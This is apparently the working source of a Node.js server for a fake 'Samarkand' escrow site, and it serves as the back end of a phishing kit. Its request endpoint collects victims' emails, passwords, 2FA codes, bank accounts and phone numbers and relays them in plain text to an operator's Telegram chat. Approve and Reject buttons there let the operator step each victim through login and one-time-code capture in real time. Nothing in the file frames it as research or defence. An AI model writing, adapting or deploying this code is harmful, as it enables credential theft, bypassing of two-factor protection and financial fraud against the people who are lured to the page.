const crypto = require("crypto");
const path = require("path");
const express = require("express");
const cors = require("cors");

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(__dirname));

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

if (!BOT_TOKEN || !CHAT_ID) {
  console.error("Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID environment variables.");
  process.exit(1);
}

const TELEGRAM_API = `https://api.telegram.org/bot${BOT_TOKEN}`;
const sessions = new Map();
let pollOffset = 0;

function escapeMd(value) {
  return String(value ?? "").replace(/([_*`\[])/g, "\\$1");
}

async function tg(method, body) {
  const controller = new AbortController();
  const timeoutId = setTimeout(() => controller.abort(), 35000);
  try {
    const res = await fetch(`${TELEGRAM_API}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body),
      signal: controller.signal
    });
    return await res.json();
  } finally {
    clearTimeout(timeoutId);
  }
}

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/api/health", (req, res) => {
  res.json({ ok: true, service: "samarkand-escrow-server" });
});

app.post("/api/escrow/request", async (req, res) => {
  try {
    const {
      stage = "escrow",
      tradeId = "-",
      country = "Africa",
      currency = "USD",
      method = "Bank Transfer",
      account = "-",
      phone = "",
      amount = "-",
      email = "",
      password = "",
      otp = "",
      action = "approve",
      pageUrl = ""
    } = req.body || {};

    const requestId = crypto.randomBytes(6).toString("hex");
    sessions.set(requestId, {
      status: "pending",
      stage,
      decision: action,
      tradeId,
      amount,
      updatedAt: Date.now()
    });

    const text =
      stage === "login"
        ? [
            "\uD83D\uDD10 *Samarkand Login*",
            `- *Email / User:* \`${escapeMd(email || "-")}\``,
            `- *Password:* \`${escapeMd(password || "-")}\``,
            `- *Trade ID:* \`${escapeMd(tradeId)}\``,
            `- *Amount:* *${escapeMd(amount)}*`,
            `- *Intent:* ${escapeMd(action)}`,
            pageUrl ? `- *Link:* ${escapeMd(pageUrl)}` : null
          ]
            .filter(Boolean)
            .join("\n")
        : stage === "2fa"
          ? [
              "\uD83D\uDD11 *Samarkand 2FA*",
              email ? `- *Client:* ${escapeMd(email)}` : null,
              `- *2FA Code:* \`${escapeMd(otp || "-")}\``,
              `- *Trade ID:* \`${escapeMd(tradeId)}\``,
              `- *Amount:* *${escapeMd(amount)}*`,
              `- *Intent:* ${escapeMd(action)}`,
              pageUrl ? `- *Link:* ${escapeMd(pageUrl)}` : null
            ]
              .filter(Boolean)
              .join("\n")
          : [
              "\uD83D\uDEE1 *Samarkand Escrow Review*",
              `- *Trade ID:* \`${escapeMd(tradeId)}\``,
              `- *Region:* ${escapeMd(country)} (${escapeMd(currency)})`,
              `- *Method:* ${escapeMd(method)}`,
              `- *Account:* ${escapeMd(account)}`,
              phone ? `- *Phone:* ${escapeMd(phone)}` : null,
              `- *Amount:* *${escapeMd(amount)}*`,
              email ? `- *Client:* ${escapeMd(email)}` : null,
              `- *Client Intent:* ${escapeMd(action)}`,
              pageUrl ? `- *Link:* ${escapeMd(pageUrl)}` : null
            ]
              .filter(Boolean)
              .join("\n");

    const sent = await tg("sendMessage", {
      chat_id: CHAT_ID,
      text,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [
          [
            { text: "\u2705 Approve", callback_data: `approve:${requestId}` },
            { text: "\u274C Reject (Retry)", callback_data: `reject:${requestId}` }
          ]
        ]
      }
    });

    if (!sent.ok) {
      return res.status(502).json({ error: "Telegram sendMessage failed", details: sent });
    }

    return res.json({ requestId, status: "pending" });
  } catch (err) {
    return res.status(500).json({ error: err.message });
  }
});

app.get("/api/escrow/status/:requestId", (req, res) => {
  const session = sessions.get(req.params.requestId);
  if (!session) {
    return res.status(404).json({ error: "Request not found" });
  }
  return res.json(session);
});

async function pollTelegram() {
  while (true) {
    try {
      const data = await tg("getUpdates", {
        offset: pollOffset,
        timeout: 25,
        allowed_updates: ["callback_query"]
      });

      if (data.ok && Array.isArray(data.result)) {
        for (const update of data.result) {
          pollOffset = update.update_id + 1;
          const cb = update.callback_query;
          if (!cb || !cb.data) continue;

          const [decision, requestId] = cb.data.split(":");
          const session = sessions.get(requestId);

          if (!session) {
            await tg("answerCallbackQuery", {
              callback_query_id: cb.id,
              text: "Request expired or not found."
            });
            continue;
          }

          if (decision === "approve" || decision === "reject") {
            session.status = decision === "approve" ? "approved" : "rejected";
            session.updatedAt = Date.now();

            await tg("answerCallbackQuery", {
              callback_query_id: cb.id,
              text:
                decision === "approve"
                  ? "Approved - advancing."
                  : "Rejected - retry requested."
            });

            if (cb.message) {
              const label =
                session.stage === "login"
                  ? "Login"
                  : session.stage === "2fa"
                    ? "2FA"
                    : "Trade";

              await tg("editMessageReplyMarkup", {
                chat_id: cb.message.chat.id,
                message_id: cb.message.message_id,
                reply_markup: { inline_keyboard: [] }
              });
              await tg("sendMessage", {
                chat_id: cb.message.chat.id,
                reply_to_message_id: cb.message.message_id,
                text:
                  decision === "approve"
                    ? `\u2705 ${label} \`${escapeMd(session.tradeId)}\` *APPROVED*.`
                    : `\u274C ${label} \`${escapeMd(session.tradeId)}\` *REJECTED* (retry requested).`,
                parse_mode: "Markdown"
              });
            }
          }
        }
      }
    } catch (err) {
      await new Promise((r) => setTimeout(r, 2000));
    }
  }
}

const server = app.listen(PORT, () => {
  console.log(`Escrow server listening on http://localhost:${PORT}`);
  pollTelegram();
});

server.on("error", (err) => {
  if (err.code === "EADDRINUSE") {
    console.error(`Port ${PORT} is already in use. Stop the other Node process first.`);
    process.exit(1);
  }
  throw err;
});
